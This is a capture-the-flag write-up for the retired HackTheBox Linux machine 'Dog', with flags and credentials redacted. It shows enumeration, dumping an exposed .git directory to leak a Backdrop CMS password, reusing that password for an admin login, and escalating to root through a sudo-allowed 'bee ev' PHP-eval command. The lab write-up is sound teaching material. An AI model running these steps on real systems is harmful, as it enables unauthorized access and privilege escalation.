---
title: Dog
platform: HackTheBox
os: Linux
difficulty: Easy
status: published
tags: [htb, linux, git, backdrop-cms, sudo]
summary: An exposed .git directory leaks a Backdrop CMS password; the admin panel plus a sudo-allowed bee command leads to root.
---

> Retired machine. Credentials and flags redacted — solve it yourself.

## Summary
Exposed `.git/` leaks a Backdrop CMS DB password and a support email. Those log into the admin panel. A `sudo`-allowed `bee` command on the box gives root.

## Enumeration
```bash
nmap -sC -sV -p- 10.129.40.156 -v
```
```
22/tcp open  ssh   OpenSSH 8.2p1 Ubuntu
80/tcp open  http  Apache httpd 2.4.41
|  http-git: Git repository found at /.git/
```
- Site: a login form with password-reset-by-email. Running **Backdrop CMS 1.0**.
- Gobuster found extra endpoints but nothing critical.

## Foothold
- Exposed Git repo:
```bash
curl http://10.129.40.156/.git/HEAD
```
- Dumped the repo and grepped for secrets:
```bash
grep -R 'password' .   # settings.php → mysql://root:<redacted>@127.0.0.1/backdrop
```
- Also found a support email in the repo that mapped to a real user account.
- Logged into the Backdrop **admin panel** using that email + the DB password.
- Admin panel was restricted (couldn't upload modules / edit PHP freely).

## Privilege Escalation
- SSH'd in as a discovered user account.
```bash
sudo -l
# (ALL : ALL) /usr/local/bin/bee
```
- `bee` is Backdrop's CLI and can evaluate PHP → run commands as root:
```bash
cd /var/www/html/
sudo /usr/local/bin/bee ev "system('cat /root/root.txt')"
```

## Lessons Learned
- Always check for an exposed `/.git/` and dump it.
- Reuse leaked DB creds against app logins.
- `sudo -l` + GTFOBins-style abuse of app CLIs (`bee ev`) is a classic root path.
